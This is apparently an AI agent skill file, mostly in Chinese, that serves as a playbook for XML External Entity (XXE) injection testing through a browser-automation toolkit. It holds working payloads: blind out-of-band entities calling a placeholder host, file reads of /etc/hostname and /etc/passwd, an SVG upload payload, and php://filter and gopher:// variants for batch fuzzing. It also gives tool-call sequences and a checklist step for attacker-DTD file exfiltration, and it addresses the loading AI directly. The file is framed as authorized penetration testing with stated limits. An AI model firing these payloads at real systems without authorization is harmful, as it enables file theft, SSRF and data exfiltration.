---
name: xxe-xml-external-entity
description: >-
  XXE playbook. Use when XML, SVG, OOXML, SOAP, or parser-driven imports may resolve external entities, files, or internal network resources.
---

> **P3-CORE-SPLIT**：本 playbook 已拆分为薄核心 + 参考文件。完整 XXE 载荷（经典/盲带外/SVG/Office/SOAP/SSRF/XInclude/协议处理器/绕过/本地 DTD §1·§3–§11·§13）见 `references/xxe-xml-external-entity_details.md`；本文件只保留**可执行核心**（网页流适配 · 速查 · 路由 · 攻击面发现 · 快速检测清单 · 测试清单）。具体载荷/命令/利用步骤按需 Read 该参考文件。

> **网页流执行适配（落实 sec-workflow §0.1 铁律 #2 · 强制）**：完整约束见 `sec-workflow/references/playbook_contract.md` §网页流适配（secbrowser 唯一底座、RPC 单一真相源 `secbrowser-agent/references/api.md`、禁止手拼重放）。


> **本类 secbrowser 验证思路**：按下述 ①–⑦ 步执行（secbrowser 唯一执行底座）。
> ① **怎么想（思路来源）**：XXE 的入口不一定是"XML 接口"——**任何会解析 XML 的地方都算**：SOAP 接口 · SVG 上传 · DOCX/XLSX/PPTX 文档（本质是 zip 里嵌 XML）· RSS/Atom feed · SAML 断言（SAML Response 是标准 XML，这是最容易被忽略的入口）· SOAP/UDDI · 应用服务器的 WSDL · 某些"导入/导出"功能 · 移动端同步接口。判据是**服务端真的走了 XML 解析器**（看到 Content-Type 为 `text/xml`/`application/xml`、SOAP envelope、`<svg`、`.docx` 二进制里含 XML 都算）。
>
> ② **怎么构造（变形清单）**：
> - 盲带外（危害最低，优先用它判存在性）：`<!DOCTYPE r [<!ENTITY xxe SYSTEM "http://$OOB_HOST/<probe>">]>` + 元素内 `&xxe;`
> - 读本地文件（证明危害用，**只读无害文件**）：`file:///etc/hostname`（优于 `/etc/passwd`，不落敏感信息）· `file:///C:/Windows/win.ini`（Windows 目标）
> - 参数实体 + 外部 DTD（无回显但能带外）：`%xxd;` 间接引用
> - 编码绕过：UTF-8 BOM 前缀 + 实体声明（PHP `libxml` 历史绕过）· 换行/CR 注入分隔 `SYSTEM` 关键字 · UTF-16 编码 XML
> - Blind XXE 的二阶利用：让目标把含外部实体的 XML 交给**另一个解析器**（DOCX→预览服务是常见二阶路径）
> - 变形批量：把 `file://` / `php://` / `expect://` / `gopher://` / `http://` 五种协议塞进 SYSTEM 一起跑，看哪些协议不过滤
>
> ③ **怎么判成功/失败信号**：
> - 带外：`webhook.start` → `webhook.list` 出现回连（回连里带源 IP/UA → 证明服务端出网）
> - 读文件：响应中含该文件内容特征
> - 失败信号：返回 `XML Syntax Error` 且**不带**自定义实体名 → 解析器已启动但实体被禁（要看错误串区分"没解析"和"解析了但禁了"）；`500` + 空体 → 看 `packet.detail` 的完整响应体再判
> - **XInclude 单独测**：某些解析器禁了 DTD 但认 XInclude，`<xi:include href="file:///etc/hostname" parse="text"/>` 是变形路线之一
>
> ④ **失败换哪个维度**：① **换载体**（SOAP→SVG 上传→DOCX→SAML→RSS）② 换协议（file→php://filter→gopher）③ 换解码层（UTF-16/BOM/换行注入）④ 换解析器路径（走 XInclude 而非 DTD）⑤ 换判定手段（回显型不通就转 OOB 带外）
>
> ⑤ **具体 RPC 序列**：
> ```
> # 1) 先找 XML 解析点
> packet.search {"query":"Content-Type: text/xml|application/xml|SOAPEnvelope|<svg"}
> recon.fingerprint {"host":"<host>"}              # 看有没有 SOAP/webservice 框架指纹
> # 2) 盲带外判定存在性（零危害）
> webhook.start {"port":0}
> repeater.send {"request":{"method":"POST","url":"<SOAP 接口>","headers":{"Content-Type":"application/xml"},"body":"<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "http://$OOB_HOST:<port>/xxe">]><r>&xxe;</r>"}}
> webhook.list {}
> # 3) 读无害文件证明危害
> repeater.send {"request":{...,"body":"<?xml version="1.0"?><!DOCTYPE r [<!ENTITY f SYSTEM "file:///etc/hostname">]><r>&f;</r>"},"match":"[\s\S]+"}
> # 4) 文件上传型（DOCX/SVG）：浏览器发包后抓真实 multipart 复刻
> browser.uploadFile {"tabId":0,"selector":"input[type=file]","file":{"name":"t.svg","contentType":"image/svg+xml","content":"<svg xmlns="http://www.w3.org/2000/svg"><!DOCTYPE s [<!ENTITY x SYSTEM "file:///etc/hostname">]><text>&x;</text></svg>"}}
> browser.packetDetail {"packetId":<n>}            # 看真实 Content-Type/边界
> repeater.send {"request":{...,"files":[...]}}     # 复刻改类型
> # 5) 变形批量
> intruder.run {"target":{...},"positions":{"SYSTEM":"§"},"payloads":["file:///etc/hostname","http://$OOB_HOST/x","php://filter/convert.base64-encode/resource=etc/hostname","gopher://127.0.0.1:25/"]}
> ```
>
> ⑥ **判定的硬门槛**：必须有**外部实体被实际解析**的证据（OOB 回连 / 文件内容回显 / 报错串中出现自定义实体名）。仅"XML 接口存在"不构成发现。
>
> ⑦ **红线**：**只读 `file:///etc/hostname`、`win.ini` 这类无害文件**，不读 `/etc/shadow`、不读应用源码与配置；不落地外链 DTD 到第三方服务器（用本地 `webhook.start`）；不构造二阶/存储型 XXE 去打第三方系统。


**执行契约（照 sec-workflow 执行）**：完整执行契约见 `sec-workflow/references/playbook_contract.md` §执行契约（载荷原样使用、落库前对照 checklist·CWE·OWASP·评级、对齐 `sec-report` §1.1）。

### 速查（基于原文）
- **触发关键词**：XML 解析、外部实体、文件/内网读取、OOB 带外
- **核心检测**：经典 XXE 实体载荷见 `references/xxe-xml-external-entity_details.md`（读 `file:///etc/passwd` 或盲带外判定）
- **验证要点**：
  - 找 XML 输入点或 JSON→XML 转换点
  - 发送基础实体 `<!ENTITY xxe "test">` 看是否反射
  - 反射则读文件 `file:///etc/passwd`
  - 无反射则通过 Collaborator URL 做 OOB 测试
  - 尝试 SVG 上传 / Content-Type 改 application/xml / XInclude

# SKILL: XML External Entity Injection (XXE) — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Expert XXE techniques. Covers all injection contexts (SOAP, REST JSON→XML parsers, Office files, SVG), OOB exfiltration (critical when direct read fails), blind XXE detection, and XXE-to-SSRF chain. Base models often miss OOB and non-XML context XXE. For real-world CVE chains, Office docx XXE step-by-step, PHP expect:// RCE, and Solr XXE+RCE, load the companion [SCENARIOS.md](./SCENARIOS.md).

## 0. RELATED ROUTING

Also load:

- [upload insecure files](../upload-insecure-files/SKILL.md) when XXE is reachable through SVG, OOXML, import, or preview pipelines

### Extended Scenarios

Also load [SCENARIOS.md](./SCENARIOS.md) when you need:
- Apache Solr XXE + RCE chain (CVE-2017-12629) — XXE to read config, then VelocityResponseWriter for RCE
- Office docx XXE step-by-step — unzip → inject DOCTYPE into `word/document.xml` or `[Content_Types].xml` → repackage → upload
- DOCTYPE-based blind SSRF — `PUBLIC` external DTD reference triggers HTTP callback without entity reflection
- PHP `expect://` protocol via XXE — direct command execution when expect extension is installed
- Blind XXE via error messages — force file path error that leaks content in exception text
- XXE in SOAP web services — inject entities into SOAP Envelope/Body elements

---

## 2. ATTACK SURFACE DISCOVERY

### Direct XML Inputs
- SOAP endpoints (`text/xml`, `application/soap+xml`)
- REST APIs accepting `application/xml`
- File upload: `.xlsx`, `.docx`, `.pptx` (Office Open XML)
- SVG uploads (SVG is XML)
- RSS/Atom feed parsers
- Web services with XML config import

### Non-Obvious XML Processing
Change `Content-Type` header on **any** JSON POST to:
```
Content-Type: application/xml
```
Then rewrite body as XML — many backends use dual-format parsers or auto-detect.

### PDF Generators
Some HTML→PDF tools (wkhtmltopdf, PrinceXML) execute SSRF via embedded URLs but also parse external entities in SVG/XML included in the HTML.

---

## 12. QUICK DETECTION CHECKLIST

```
□ Find XML input point (or JSON→XML transformation)
□ Send basic entity: <!ENTITY xxe "test"> → &xxe; in body → does "test" reflect?
□ If yes → file read: SYSTEM "file:///etc/passwd"
□ If no reflection → OOB test via Collaborator URL
□ If OOB hit → set up attacker DTD for file exfiltration
□ Try SVG upload with XXE
□ Try Content-Type: application/xml on JSON endpoints
□ Try XInclude if DOCTYPE-based fails
```

> 完整载荷与攻击面代码（§1·§3–§11·§13）见 `references/xxe-xml-external-entity_details.md`（需要时显式 Read）。

---

## 1,3–11,13. 利用节（载荷目录）

- **§1 CLASSIC XXE PAYLOAD** — 基础外部实体文件读
- **§3 OOB XXE** — 盲探测 / 攻击者 DTD 外带 / 报错型 OOB
- **§4 FILE READ TARGETS** — Linux/Windows 敏感路径清单
- **§5 SVG XXE** — 上传型 SVG 实体注入
- **§6 OFFICE FILE XXE** — docx/xlsx/pptx 注入与重打包
- **§7 SOAP ENDPOINT XXE** — SOAP Envelope 实体注入
- **§8 XXE → SSRF CHAIN** — 内网元数据/服务读取
- **§9 XInclude ATTACK** — 无 DOCTYPE 时的替代路径
- **§10 PROTOCOL HANDLERS** — http/file/php://filter/ftp/gopher
- **§11 BYPASSING DEFENSES** — 禁 DOCTYPE / schema / 编码 / OOB 受限
- **§13 LOCAL DTD INJECTION** — 盲 XXE 放大（本地 DTD 覆盖 + 常见路径）

> 上述各节全部载荷见 `references/xxe-xml-external-entity_details.md`（需要时显式 Read）。

---

> 具体载荷/命令/利用步骤见 `references/xxe-xml-external-entity_details.md`（需要时显式 Read）。
